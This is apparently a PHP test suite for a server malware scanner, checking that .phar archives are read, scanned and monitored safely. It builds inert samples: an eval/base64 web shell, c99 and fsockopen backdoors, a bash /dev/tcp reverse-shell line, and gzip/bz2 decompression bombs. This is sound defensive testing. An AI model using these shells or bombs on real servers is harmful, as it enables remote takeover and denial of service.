<?php
/**
 * SERV-226 (major): a .phar file was never scanned and never watched.
 *
 * The scan's walk and the live monitor both opened a file as PHP only when its
 * name ended in php, php0-99, pht, phtml or phps. A web shell saved as x.phar
 * was never read, by either engine, while the same bytes saved as x.php were
 * quarantined (Shakaal's phar98scan repro: "x.zip.phar: NONE",
 * "plain.php: deleted"). A web server that maps .phar to PHP runs that file,
 * and so does any include() of it.
 *
 * Now .phar is a PHP name in both engines. A real phar archive (phar, zip or
 * tar format, gzip or not) is read byte by byte, never with PHP's Phar class,
 * which unserializes an attacker's metadata. Its stub runs, so it gets every
 * rule, exactly as a .php file. The code inside it does not run from where it
 * is, so a match there is reported and left in place (as SERV-56 archives).
 * Bounds: 2,000 entries, 20 MB of code, 10 seconds; past them the file is "not
 * fully read", never clean. An archive that will not parse is judged as PHP
 * text on its first 64 KB, and the finding says so.
 *
 * Genuine tools stay silent: composer.phar (809 code files), wp-cli.phar (925)
 * and phpunit.phar (1,227) each carry a proc_open() helper that the flat
 * stdin_exec pattern matches, which is why the flat patterns are not asked of
 * a file inside an archive. Set SG_PHAR_DIR to a folder holding the real
 * downloads to judge them here; otherwise phars PHP builds are judged.
 *
 * Back-door stand-ins are assembled in memory; the ones written to disk (the
 * end-to-end half) are written only on Linux (t_hostile_skip). All inert.
 */
require_once __DIR__ . '/assert.php';
// Assembly 4.43.3: the fixtures below build archives of 50 MB and more in this
// process; AlmaLinux's php.ini caps a CLI at 128 MB and the compose suite died
// here (Allowed memory size exhausted, line 47). The product's own limits are
// set by scan_memory_mb and rt_memory_mb and are tested below, not by this.
ini_set('memory_limit', '1024M');
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';
$repo = $ctx['repo'];
$pr = $repo . '/backend/lib/PharRead.php';
t_ok(is_file($pr), 'the archive reader exists (4.43.2 and earlier had none: .phar was never opened)');
if (!is_file($pr)) { return; }
require_once $pr;
require_once $repo . '/backend/lib/Scanner.php';

/** A phar-format archive, as PHP writes it. $gz: each file gzip-deflated (flag 0x1000). */
function t226_phar(string $stub, array $files, bool $gz = false, string $meta = ''): string
{
    $man = ''; $data = '';
    foreach ($files as $n => $c) {
        $cc = $gz ? gzdeflate($c) : $c;
        $man .= pack('V', strlen($n)) . $n . pack('VVVVVV', strlen($c), 0, strlen($cc), crc32($c), 0x1B6 | ($gz ? 0x1000 : 0), 0);
        $data .= $cc;
    }
    $alias = 't.phar';
    $body = pack('V', count($files)) . "\x11\x00" . pack('V', 0x10000) . pack('V', strlen($alias)) . $alias
          . pack('V', strlen($meta)) . $meta . $man;
    return $stub . pack('V', strlen($body)) . $body . $data;
}

/** A phar of entries already packed: [name, bytes as stored, stated size, flags]. A bomb states 10 bytes. */
function t226_phar_raw(string $stub, array $entries): string
{
    $man = ''; $data = '';
    foreach ($entries as [$n, $cc, $usize, $flag]) {
        $man .= pack('V', strlen($n)) . $n . pack('VVVVVV', $usize, 0, strlen($cc), 0, 0x1B6 | $flag, 0);
        $data .= $cc;
    }
    $body = pack('V', count($entries)) . "\x11\x00" . pack('V', 0x10000) . pack('V', 6) . 't.phar' . pack('V', 0) . $man;
    return $stub . pack('V', strlen($body)) . $body . $data;
}

/** $mb MB of zeros, packed a megabyte at a time: the bomb is built without holding what it unpacks to. */
function t226_bomb(string $kind, int $mb): string
{
    $z = str_repeat("\0", 1 << 20);
    if ($kind === 'bz2') {
        $fp = fopen('php://memory', 'w+');
        $f = stream_filter_append($fp, 'bzip2.compress', STREAM_FILTER_WRITE, ['blocks' => 9]);
        for ($i = 0; $i < $mb; $i++) { fwrite($fp, $z); }
        stream_filter_remove($f);
        rewind($fp);
        return (string) stream_get_contents($fp);
    }
    $ctx = deflate_init($kind === 'gzip' ? ZLIB_ENCODING_GZIP : ZLIB_ENCODING_RAW, ['level' => 9]);
    $o = '';
    for ($i = 0; $i < $mb; $i++) { $o .= deflate_add($ctx, $z, ZLIB_NO_FLUSH); }
    return $o . deflate_add($ctx, '', ZLIB_FINISH);
}

$shell  = str_replace('~', '', "<?php @ev~al(base~64_decode(\$_PO~ST['x'])); ");
$halt   = "__HALT_COMPILER(); ?>\r\n";
$benign = "<?php Phar::mapPhar('t.phar'); require 'phar://t.phar/src/main.php'; " . $halt;
$lib    = ['src/main.php' => "<?php namespace T; function main() { return 1; }\n", 'README.md' => "# t\n", 'composer.json' => '{}'];
$bin    = '/home/a/public_html/wp-content/plugins/tool/bin';

// 1. The name. Both engines' lists, and the walk's own gate.
t_ok(Heuristics::isPhpName("$bin/x.phar"), 'the scan takes .phar for a PHP name (it did not: x.phar was never read)');
t_ok(Heuristics::shouldInspect("$bin/x.phar", 100), 'the walk opens a .phar file');
t_ok(Heuristics::isPhpName("$bin/X.PHAR"), 'any case, as .PHP');
t_ok(!Heuristics::isPhpName("$bin/x.phar.txt") && !Heuristics::isPhpName("$bin/x.pharx"), 'only the last extension counts, as for .php');
$mon = (string) file_get_contents($repo . '/backend/daemon/monitor.py');
t_ok(preg_match("/^_PHP_NAME = re\\.compile\\(r'[^']*\\|phar\\)/m", $mon) === 1, 'the monitor takes .phar for a PHP name too, so it watches it');

// 2. The reader, in memory: every layout says where its stub and code are.
$r = PharRead::read(t226_phar($shell . $halt, $lib));
t_eq(['archive', 'phar', true], [$r['kind'], $r['format'], $r['complete']], 'a phar-format archive is read as one, completely');
t_contains($r['stub'], '$_POST', 'its stub is what the rules read: the part that runs');
t_eq(['src/main.php'], array_column($r['entries'], 0), 'the code inside is listed; README and composer.json are not code');
$r = PharRead::read(t226_phar($benign, $lib, true));
t_eq(['archive', ['src/main.php']], [$r['kind'], array_column($r['entries'], 0)], 'gzip-compressed entries are unpacked for the rules');
t_eq("<?php namespace T; function main() { return 1; }\n", $r['entries'][0][1] ?? null, 'and unpacked to the bytes that were packed');
$r = PharRead::read(gzencode(t226_phar($benign, $lib)));
t_eq(['archive', 'phar'], [$r['kind'], $r['format']], 'a phar gzip-compressed as a whole is read inside');
$r = PharRead::read(t226_phar($benign, $lib, false, 'O:8:"stdClass":0:{}'));
t_eq('archive', $r['kind'], 'serialized metadata is stepped over, never unserialized');
$r = PharRead::read($shell);
t_eq(['text', $shell], [$r['kind'], $r['stub']], 'plain PHP with a .phar name is read whole, as a .php');

// Will not parse: judged as text, and says why.
$bad = $shell . $halt . pack('V', 0xFFFFFF) . 'xx';
$r = PharRead::read($bad);
t_eq('broken', $r['kind'], 'a manifest that lies about its length is not taken for an archive');
t_contains($r['why'], 'could not be read as an archive', 'and the finding will say so');
t_contains($r['stub'], '$_POST', 'its first bytes are still judged as PHP');
t_ok(!$r['complete'], 'a broken archive is never "fully read"');
$pad = str_replace('~', '', '<?php ' . str_repeat('/' . '/ pad' . "\n", 20000) . "@ev~al(\$_PO~ST['x']); ") . $halt . 'junk';
t_contains(PharRead::read($pad)['stub'], '$_POST', 'past 64 KB, everything before __HALT_COMPILER() is judged: all of it can run');
$r = PharRead::read("PK\x03\x04" . $shell);
t_eq('broken', $r['kind'], 'a zip header glued onto PHP is no archive');
t_eq(0, strpos($r['stub'], "PK\x03\x04"), 'and is judged with its header, so SERV-219 still sees PK before <?php');

// Bounds. Never "clean" past them, and never slow.
$many = [];
for ($i = 0; $i <= PharRead::MAX_ENTRIES; $i++) { $many["src/f$i.php"] = "<?php return $i;\n"; }
$r = PharRead::read(t226_phar($benign, $many));
t_eq([false, PharRead::MAX_ENTRIES], [$r['complete'], count($r['entries'])], 'more than 2,000 entries: the first 2,000 read, the rest named as not read');
t_contains($r['why'], 'not fully read', 'and the reason says so');
$big = t226_phar($benign, ['src/a.php' => '<?php /*' . str_repeat('a', 12 << 20) . '*/', 'src/b.php' => '<?php /*' . str_repeat('b', 12 << 20) . '*/',
                          'src/c.php' => '<?php /*' . str_repeat('c', 26 << 20) . '*/']);
$t0 = microtime(true);
$r = PharRead::read($big);
$secs = microtime(true) - $t0;
t_ok(strlen($big) > 50000000, 'the bound case really is a 50 MB phar');
t_eq(false, $r['complete'], 'a 50 MB phar is "not fully read", not clean');
t_contains($r['why'], 'bytes of code', 'because of the 20 MB bound, said in words');
t_ok($secs < PharRead::MAX_SECONDS, sprintf('and it took %.1f s, inside the 10 s bound', $secs));
unset($big, $many);
$r = PharRead::read(t226_phar($benign, $lib), microtime(true) - 1);
t_eq(false, $r['complete'], 'past the deadline the archive is not fully read');

// Shakaal #25: decompression bombs. 100 MB of zeros packs into a few KB and
// states a size of 10 bytes; the reader must stop at 20 MB, say "too large",
// and never hold the 100 MB. 4.43.3's first cut called bzdecompress() and
// gzinflate() unbounded: 435 bytes took the scan to 1.2 GB.
$bz = function_exists('bzopen') && in_array('bzip2.*', stream_get_filters(), true);
t_ok($bz || PHP_OS_FAMILY === 'Windows', 'PHP has bz2 here, so the bz2 cases run (only Windows dev PHP may lack it)');
$bombs = ['a gzip-packed entry' => ['phar', 'raw', 0x1000], 'a whole-file gzip phar' => ['whole', 'gzip', 0]];
if ($bz) { $bombs += ['a bz2-packed entry' => ['phar', 'bz2', 0x2000], 'a whole-file bz2 phar' => ['whole', 'bz2', 0]]; }
$pyBombs = [];
foreach ($bombs as $what => [$shape, $kind, $flag]) {
    $c = t226_bomb($kind, 100);
    $file = $shape === 'whole' ? $c : t226_phar_raw($benign, [['src/a.php', $c, 10, $flag]]);
    $pyBombs[$what] = $file;
    gc_collect_cycles();
    $m0 = memory_get_usage();
    if (function_exists('memory_reset_peak_usage')) { memory_reset_peak_usage(); }
    $base = memory_get_peak_usage();
    $t0 = microtime(true);
    $r = PharRead::read($file);
    $secs = microtime(true) - $t0;
    $grew = (memory_get_peak_usage() - max($m0, function_exists('memory_reset_peak_usage') ? $m0 : $base)) >> 20;
    t_ok(strlen($file) < 1 << 20, "$what: the bomb is " . strlen($file) . ' bytes for 100 MB');
    t_eq(false, $r['complete'], "$what: not fully read");
    t_contains($r['why'], 'too large', "$what: and the reason says too large");
    t_ok($grew < 80, "$what: the reader held about {$grew} MB, not the 100 MB it unpacks to");
    t_ok($secs < PharRead::MAX_SECONDS, sprintf('%s: and stopped in %.1f s', $what, $secs));
    unset($c, $file, $r);
}
t_ok(PHP_OS_FAMILY === 'Windows' || $bz, 'the bz2 bombs were run');

// Shakaal #27: a whole-file bz2 phar was read as "text", on compressed bytes.
if ($bz) {
    $fp = fopen('php://memory', 'w+');
    $f = stream_filter_append($fp, 'bzip2.compress', STREAM_FILTER_WRITE);
    fwrite($fp, t226_phar($benign, $lib)); stream_filter_remove($f); rewind($fp);
    $r = PharRead::read((string) stream_get_contents($fp));
    t_eq(['archive', 'phar', ['src/main.php'], true], [$r['kind'], $r['format'], array_column($r['entries'], 0), $r['complete']],
         'a whole-file bz2 phar is opened like a gzip one, and its code read');
    $r = PharRead::read(t226_phar_raw($benign, [['src/main.php', bzcompress("<?php echo 1;\n"), 14, 0x2000]]));
    t_eq([['src/main.php', "<?php echo 1;\n"]], $r['entries'], 'a bz2-packed entry unpacks to its bytes');
}
// Shakaal #29: bz2 goes through a tmpfile() copy, which a kill -9 mid-read
// (a timeout, the OOM killer) used to leave in /tmp for good, at any size.
if ($bz) {
    t_eq(null, PharRead::unpack(str_repeat('x', PharRead::MAX_BYTES + 1), 'bz2', PharRead::MAX_BYTES),
         'a bz2 input over 20 MB is "too large" before any copy is made');
}
if ($bz && PHP_OS_FAMILY === 'Linux' && is_dir('/proc/self/fd')) {
    $tmpd = $ctx['sandbox'] . '/bz29';
    @mkdir($tmpd, 0700, true);
    // 12 MB that does not compress: bzread() takes a second or two, and the
    // child is killed while it is in it, with the copy open.
    $kid = $ctx['sandbox'] . '/bz29.php';
    file_put_contents($kid, '<?php require ' . var_export($pr, true) . '; $d = bzcompress(random_bytes(12 << 20), 1);'
        . ' fwrite(STDOUT, "GO\n"); PharRead::unpack($d, "bz2", PharRead::MAX_BYTES); fwrite(STDOUT, "DONE\n");');
    $pp = proc_open([PHP_BINARY, '-d', 'sys_temp_dir=' . $tmpd, '-d', 'memory_limit=512M', $kid], [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
    $pid = (int) proc_get_status($pp)['pid'];
    $seen = null;
    $until = microtime(true) + 60;
    while ($seen === null && microtime(true) < $until && proc_get_status($pp)['running']) {
        foreach (glob("/proc/$pid/fd/*") ?: [] as $fd) {
            $l = (string) @readlink($fd);
            if (strpos($l, $tmpd . '/') === 0) { $seen = $l; break; }
        }
        if ($seen === null) { usleep(2000); }
    }
    if ($seen !== null) { function_exists('posix_kill') ? posix_kill($pid, 9) : exec('kill -9 ' . $pid); }
    while (proc_get_status($pp)['running']) { usleep(10000); }
    $said = stream_get_contents($pipes[1]);
    proc_close($pp);
    t_ok($seen !== null, 'the child was caught holding its bz2 copy, and killed with -9 there' . ($seen ? '' : ': ' . trim($said)));
    t_contains((string) $seen, '(deleted)', 'while it read, the copy already had no name in the temp dir');
    t_eq([], array_values(array_diff(scandir($tmpd) ?: [], ['.', '..'])), 'after kill -9 mid-read, nothing is left in the temp dir');
    t_ok(strpos($said, 'DONE') === false, 'and the kill really came mid-read, not after');
}
t_eq('broken', PharRead::read("BZh9" . str_repeat('x', 40))['kind'], 'bz2 magic with no bz2 behind it is a broken archive, judged as text');

// 3. The verdicts, in memory: the stub as a .php, the inside reported.
$h = Heuristics::evaluate("$bin/x.phar", PharRead::read(t226_phar($shell . $halt, $lib))['stub']);
$p = Heuristics::evaluate("$bin/x.php", $shell);
t_eq([$p['name'] ?? null, $p['severity'] ?? null], [$h['name'] ?? null, $h['severity'] ?? null], 'a shell stub gets the verdict the same shell gets as .php');
t_ok(empty($h['report_only']), 'and that verdict acts');
$genuineStub = PharRead::read(t226_phar($benign, $lib))['stub'];
t_eq(null, Heuristics::evaluate("$bin/t.phar", $genuineStub), 'a genuine stub (mapPhar, require phar://) is silent');
$src = t_fn_body((string) file_get_contents($repo . '/backend/lib/Scanner.php'), 'recordPharInside', 'php');
t_contains($src, 'FLAGGED_ONLY', 'a match inside an archive is recorded as report only');
t_ok(strpos($src, 'applyThreatPolicy') === false && strpos($src, 'quarantine') === false, 'and is never handed to the policy that moves files');
$src = t_fn_body((string) file_get_contents($repo . '/backend/lib/Scanner.php'), 'pharEntryVerdict', 'php');
t_contains($src, 'flatOrder', 'the flat shell patterns are asked inside an archive (Shakaal #26: c99, reverse and fsockopen shells were silent)');
t_eq(['stdin_exec'], Scanner::ARCHIVE_QUIET, 'all but stdin_exec, which wp-cli.phar and phpunit.phar match on their own proc_open() helpers');
// The shells Shakaal found silent, judged as entries of an archive.
$inside = [
    'c99_shell'        => str_replace('~', '', "<?php \$_G~ET['a'](\$_PO~ST['b']);"),
    'backdoor_connect' => str_replace('~', '', "<?php \$s = fsoc~kopen(\$_G~ET['h'], 80);"),
    'reverse_shell'    => str_replace('~', '', "<?php sys~tem('ba~sh -i >& /dev/tcp/192.0.2.1/4444 0>&1');"),
];
$sc = new Scanner();
$ev = new ReflectionMethod($sc, 'pharEntryVerdict');
if (PHP_VERSION_ID < 80100) { $ev->setAccessible(true); }
foreach ($inside as $want => $c) {
    $v = $ev->invoke($sc, "$bin/x.phar/index.php", $c);
    t_ok($v !== null, "$want inside a phar is found (it was silent)" . ($v ? ': ' . $v['name'] : ''));
}
$genuineHelper = "<?php function run(\$c) { \$p = proc_open(\$c, [0 => STDIN, 1 => STDOUT, 2 => STDERR], \$pipes); return proc_close(\$p); }";
t_eq(null, $ev->invoke($sc, "$bin/x.phar/vendor/x/Process.php", $genuineHelper), 'a CLI tool\'s own proc_open() helper inside stays silent');

// Memory ceilings, so no other file can do what the bombs did.
$sp = (string) file_get_contents($repo . '/backend/cron/scan.php');
t_ok(preg_match("/scan_memory_mb.*\\n.*ini_set\\('memory_limit'/", $sp) === 1, 'the scan sets a memory_limit from scan_memory_mb (the CLI default is often -1)');
t_ok(strpos($sp, "ini_set('memory_limit', \$sgMemMb") < strpos($sp, 'runPatternScan') || strpos($sp, 'runPatternScan') === false,
     'before any file is read');
$mm = preg_match('/^def main\(.*?(?=^def |\z)/ms', $mon, $mx) ? $mx[0] : '';
t_contains($mm, 'apply_memory_cap(conn)', 'the monitor caps its own heap at start');
t_contains($mon, 'except MemoryError:', 'and a file past the cap is "not fully checked", not a dead daemon');

// 4. The monitor's reader is the same reader, case for case.
$py = t_python();
t_ok($py !== null, 'a Python to run the monitor with');
if ($py !== null) {
    $cases = ['phar' => t226_phar($benign, $lib), 'gz' => t226_phar($benign, $lib, true), 'whole' => gzencode(t226_phar($benign, $lib)),
              'text' => '<?php echo 1;', 'broken' => $benign . pack('V', 0xFFFFFF), 'zipglue' => "PK\x03\x04<?php echo 1;"];
    $want = [];
    foreach ($cases as $k => $c) { $x = PharRead::read($c); $want[$k] = [$x['kind'], $x['format'], array_column($x['entries'], 0), $x['complete'], md5($x['stub'])]; }
    $jf = $ctx['sandbox'] . '/p226.json';
    file_put_contents($jf, json_encode(array_map('base64_encode', $cases)));
    $bf = $ctx['sandbox'] . '/b226.json';
    file_put_contents($bf, json_encode(array_map('base64_encode', $pyBombs)));
    $mf = $ctx['sandbox'] . '/p226.py';
    file_put_contents($mf, "import sys, os, json, base64, hashlib, importlib.util\nos.environ['SG_ROOT'] = sys.argv[3]\n"
        . "s = importlib.util.spec_from_file_location('m', sys.argv[1]); m = importlib.util.module_from_spec(s); s.loader.exec_module(m)\n"
        . "out = {}\n"
        . "for k, c in json.load(open(sys.argv[2])).items():\n"
        . "    r = m.phar_read(base64.b64decode(c))\n"
        . "    out[k] = [r['kind'], r['format'], [e[0] for e in r['entries']], r['complete'], hashlib.md5(r['stub']).hexdigest()]\n"
        // The verdicts, on stand-ins assembled here in memory.
        . "sh = (\"<?php @ev~al(base~64_decode($\" + \"_PO~ST['x'])); \").replace('~', '').encode()\n"
        . "p = '$bin/x.phar'\n"
        . "out['interesting'] = m.interesting(p)\n"
        . "out['stub'] = list(m.heuristic(p, sh) or [None, None])\n"
        . "out['php'] = list(m.heuristic('$bin/x.php', sh) or [None, None])\n"
        . "out['inside'] = list(m.phar_inside(p, [('src/main.php', sh)]) or [None, None])\n"
        . "import tracemalloc, time\n"
        . "for k, c in json.load(open(sys.argv[4])).items():\n"
        . "    tracemalloc.start(); t0 = time.time(); r = m.phar_read(base64.b64decode(c)); peak = tracemalloc.get_traced_memory()[1] >> 20; tracemalloc.stop()\n"
        . "    out['bomb ' + k] = [r['complete'], 'too large' in r['why'], peak < 80, time.time() - t0 < m.PHAR_MAX_SECONDS, peak]\n"
        . "for k, c in [('c99_shell', \"<?php $\" + \"_G~ET['a']($\" + \"_PO~ST['b']);\"), ('backdoor_connect', \"<?php $\" + \"s = fsoc~kopen($\" + \"_G~ET['h'], 80);\"),\n"
        . "             ('reverse_shell', \"<?php sys~tem('ba~sh -i >& /dev/tcp/192.0.2.1/4444 0>&1');\")]:\n"
        . "    out['flat ' + k] = list(m.phar_inside(p, [('index.php', c.replace('~', '').encode())]) or [None])\n"
        . "out['inside_clean'] = m.phar_inside(p, [('src/main.php', b'<?php function f() { return proc_open(\"x\", [STDIN, STDOUT, STDERR], $" . "p); }')])\n"
        . "print('JSON' + json.dumps(out))\n");
    $o = [];
    exec(escapeshellarg($py) . ' ' . escapeshellarg($mf) . ' ' . escapeshellarg($repo . '/backend/daemon/monitor.py') . ' '
         . escapeshellarg($jf) . ' ' . escapeshellarg($ctx['sandbox']) . ' ' . escapeshellarg($bf) . ' 2>&1', $o);
    $got = json_decode(substr((string) end($o), 4), true);
    t_ok(is_array($got), 'the monitor answered: ' . substr((string) end($o), 0, 120));
    $got = is_array($got) ? $got : [];
    foreach ($want as $k => $w) { t_eq($w, $got[$k] ?? null, "$k: the monitor reads it as the scan does"); }
    t_eq(true, $got['interesting'] ?? null, 'the monitor opens a .phar when it is written (it never did)');
    t_eq($got['php'] ?? 'none', $got['stub'] ?? null, 'a shell stub: the monitor gives the .php verdict');
    t_ok(($got['stub'][0] ?? null) !== null, 'and that verdict is a finding');
    t_ok(($got['inside'][0] ?? null) !== null, 'a shell inside an archive is found by the monitor');
    foreach (array_keys($pyBombs) as $what) {
        $b = $got["bomb $what"] ?? null;
        t_eq([false, true, true, true], is_array($b) ? array_slice($b, 0, 4) : null,
             "monitor, $what: not fully read, too large, under 80 MB (" . ($b[4] ?? '?') . ' MB), in time');
    }
    foreach (array_keys($inside) as $k) { t_ok(($got["flat $k"][0] ?? null) !== null, "monitor: $k inside a phar is found (it was silent)"); }
    t_eq(null, array_key_exists('inside_clean', $got) ? $got['inside_clean'] : 'missing', 'a genuine proc_open helper inside an archive is not');
    $j = preg_match('/^def judge\(.*?(?=^def )/ms', $mon, $jm) ? $jm[0] : '';
    t_contains($j, '_PHAR_INSIDE.pop(path', 'a monitor finding from inside an archive only reports (judge full=True)');
}

// 5. End to end: the scan's walk and the monitor's scan() on real files.
if (!t_hostile_skip('the end-to-end scan of a shell .phar')) {
    foreach (['auto_quarantine' => '1', 'auto_prevent' => '1', 'policy_high_action' => 'delete'] as $k => $v) { Database::setSetting($k, $v); }
    $home = $ctx['sandbox'] . '/home';
    $d = "$home/a/public_html/wp-content/plugins/tool/bin";
    $v = "$home/a/public_html/vendor/bin";
    @mkdir($d, 0755, true); @mkdir($v, 0755, true);
    file_put_contents("$d/x.phar", t226_phar($shell . $halt, $lib));
    file_put_contents("$d/plain.php", $shell);
    file_put_contents("$d/textshell.phar", $shell);
    file_put_contents("$d/inside.phar", t226_phar($benign, ['src/main.php' => $shell, 'README.md' => 'x']));
    file_put_contents("$d/broken.phar", $bad);
    // #26 and #27: a c99 shell inside; a whole-file bz2 phar with a shell inside; #25: a bz2 bomb.
    file_put_contents("$d/c99.phar", t226_phar($benign, ['index.php' => $inside['c99_shell']]));
    $fp = fopen('php://memory', 'w+'); $f = stream_filter_append($fp, 'bzip2.compress', STREAM_FILTER_WRITE);
    fwrite($fp, t226_phar($benign, ['index.php' => $inside['reverse_shell']])); stream_filter_remove($f); rewind($fp);
    file_put_contents("$d/bz.phar", (string) stream_get_contents($fp));
    file_put_contents("$d/bomb.phar", t226_phar_raw($benign, [['src/a.php', t226_bomb('bz2', 400), 10, 0x2000]]));
    file_put_contents("$v/genuine.phar", t226_phar($benign, $lib, true));
    // PHP's own writer, all formats (phar.readonly is on by default: a child).
    $build = '$p = new Phar(' . var_export("$v/t.phar", true) . '); $p["src/main.php"] = "<?php echo 1;\n"; $p["README.md"] = "x";'
           . ' $p->setStub("<?php Phar::mapPhar(); __HALT_COMPILER();"); $p->compressFiles(Phar::GZ);'
           . ' foreach (["zip" => [Phar::ZIP, Phar::NONE], "tar" => [Phar::TAR, Phar::NONE], "tgz" => [Phar::TAR, Phar::GZ]] as $k => $f) { $p->convertToExecutable($f[0], $f[1], ".$k.phar"); }';
    exec('php -d phar.readonly=0 -r ' . escapeshellarg($build) . ' 2>&1', $bo, $rc);
    t_eq(0, $rc, 'PHP built genuine phar, zip and tar phars: ' . implode(' ', $bo));
    $real = (string) getenv('SG_PHAR_DIR');
    $tools = $real !== '' ? glob(rtrim($real, '/') . '/*.phar') : [];
    foreach ($tools as $f) { copy($f, "$v/" . basename($f)); }
    if ($real !== '') { t_ok(count($tools) >= 3, 'SG_PHAR_DIR holds the real tools: ' . implode(' ', array_map('basename', $tools))); }
    else { echo "  (SG_PHAR_DIR unset: composer/wp-cli/phpunit judged by the hand-off smoke, not here)\n"; }

    $job = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'status' => 'running', 'started_at' => time(), 'scan_path' => $home]);
    gc_collect_cycles();
    $m0 = memory_get_usage();
    if (function_exists('memory_reset_peak_usage')) { memory_reset_peak_usage(); }
    (new Scanner())->runPatternScan($home, $job);
    $grew = (memory_get_peak_usage() - $m0) >> 20;
    t_ok($grew < 200, "the whole scan, a 400 MB bz2 bomb included, grew by {$grew} MB (it was 1.2 GB)");
    $row = function (string $f) {
        return Database::fetchOne('SELECT threat_name, status, action_taken, detail FROM threats WHERE file_path LIKE ? ORDER BY id DESC', ['%/' . $f]);
    };
    $php = $row('bin/plain.php');
    t_ok($php !== null && $php['status'] !== 'active', 'the .php copy is acted on, as before (the baseline)');
    $x = $row('bin/x.phar');
    t_eq([$php['threat_name'] ?? 'php', $php['status'] ?? 'php'], [$x['threat_name'] ?? null, $x['status'] ?? null],
         'a shell stub in x.phar is treated as the .php copy is (it was not read at all)');
    $x = $row('bin/textshell.phar');
    t_eq($php['status'] ?? 'php', $x['status'] ?? null, 'a plain-text shell named .phar is acted on as the .php is');
    $x = $row('bin/inside.phar');
    t_ok($x !== null, 'a shell only inside an archive is reported');
    t_eq(['active', Scanner::FLAGGED_ONLY], [$x['status'] ?? null, $x['action_taken'] ?? null], 'and left in place for a person');
    t_ok(is_file("$d/inside.phar"), 'the archive itself is still there');
    t_contains((string) ($x['detail'] ?? ''), 'src/main.php', 'the finding names the file inside');
    $x = $row('bin/broken.phar');
    t_contains((string) ($x['detail'] ?? ''), 'could not be read as an archive', 'a broken archive\'s finding says it was read as text');
    $quiet = Database::fetchAll('SELECT file_path, threat_name FROM threats WHERE file_path LIKE ?', ['%/vendor/bin/%']);
    foreach (['c99.phar' => 'c99', 'bz.phar' => 'reverse_shell'] as $f => $want) {
        $x = $row("bin/$f");
        t_eq(['active', Scanner::FLAGGED_ONLY], [$x['status'] ?? null, $x['action_taken'] ?? null], "$f: the $want shell inside is reported and left in place");
    }
    t_eq(null, $row('bin/bomb.phar'), 'the bomb is no finding');
    $logs = '';
    foreach (glob($ctx['sandbox'] . '/logs/*') ?: [] as $lf) { $logs .= (string) file_get_contents($lf); }
    t_ok(preg_match('#Not fully checked by the rules: \S*bomb\.phar -- not fully read: src/a\.php is too large#', $logs) === 1,
         'and is logged as not fully checked: too large');
    t_eq([], $quiet, 'genuine phars (hand-built, PHP-built, and SG_PHAR_DIR tools) stay silent');

    // The monitor, on the files as written.
    @mkdir("$d/m", 0755, true);
    file_put_contents("$d/m/x.phar", t226_phar($shell . $halt, $lib));
    file_put_contents("$d/m/inside.phar", t226_phar($benign, ['src/main.php' => $shell]));
    file_put_contents("$d/m/textshell.phar", $shell);
    copy("$d/c99.phar", "$d/m/c99.phar"); copy("$d/bz.phar", "$d/m/bz.phar"); copy("$d/bomb.phar", "$d/m/bomb.phar");
    $paths = array_merge(["$d/m/x.phar", "$d/m/inside.phar", "$d/m/textshell.phar", "$d/m/c99.phar", "$d/m/bz.phar", "$d/m/bomb.phar"], glob("$v/*.phar"));
    $mf = $ctx['sandbox'] . '/m226.py';
    file_put_contents($mf, "import sys, os, json, resource, importlib.util\nos.environ['SG_ROOT'] = sys.argv[2]\n"
        . "s = importlib.util.spec_from_file_location('m', sys.argv[1]); m = importlib.util.module_from_spec(s); s.loader.exec_module(m)\n"
        . "out = []\nfor p in sys.argv[3:]:\n    h = m.scan(p) if m.interesting(p) else None\n"
        . "    out.append([os.path.basename(p), h[0] if h else None, bool(m._PHAR_INSIDE.get(p)), resource.getrusage(resource.RUSAGE_SELF).ru_maxrss >> 10])\n"
        . "print('JSON' + json.dumps(out))\n");
    $o = [];
    exec('python3 ' . escapeshellarg($mf) . ' ' . escapeshellarg($repo . '/backend/daemon/monitor.py') . ' ' . escapeshellarg($ctx['sandbox'])
         . ' ' . implode(' ', array_map('escapeshellarg', $paths)) . ' 2>&1', $o);
    $m = json_decode(substr((string) end($o), 4), true);
    t_ok(is_array($m), 'the monitor judged the files: ' . substr((string) end($o), 0, 120));
    $m = is_array($m) ? $m : [];
    t_ok(($m[0][1] ?? null) !== null && empty($m[0][2]), 'monitor: a shell stub is a finding that acts');
    t_ok(($m[1][1] ?? null) !== null && !empty($m[1][2]), 'monitor: a shell inside is a finding marked report-only');
    t_ok(($m[2][1] ?? null) !== null, 'monitor: a plain-text shell named .phar is a finding');
    t_ok(($m[3][1] ?? null) !== null && !empty($m[3][2]), 'monitor: a c99 shell inside is reported only');
    t_ok(($m[4][1] ?? null) !== null && !empty($m[4][2]), 'monitor: a whole-file bz2 phar is opened, its shell reported only');
    t_eq(null, isset($m[5]) ? $m[5][1] : 'missing', 'monitor: the bomb is no finding');
    t_ok(($m[5][3] ?? 999) < 200, 'monitor: and its peak stayed under 200 MB (' . ($m[5][3] ?? '?') . ' MB; it was 422)');
    $loud = array_values(array_filter(array_slice($m, 6), function ($e) { return $e[1] !== null; }));
    t_eq([], $loud, 'monitor: genuine phars stay silent');
}
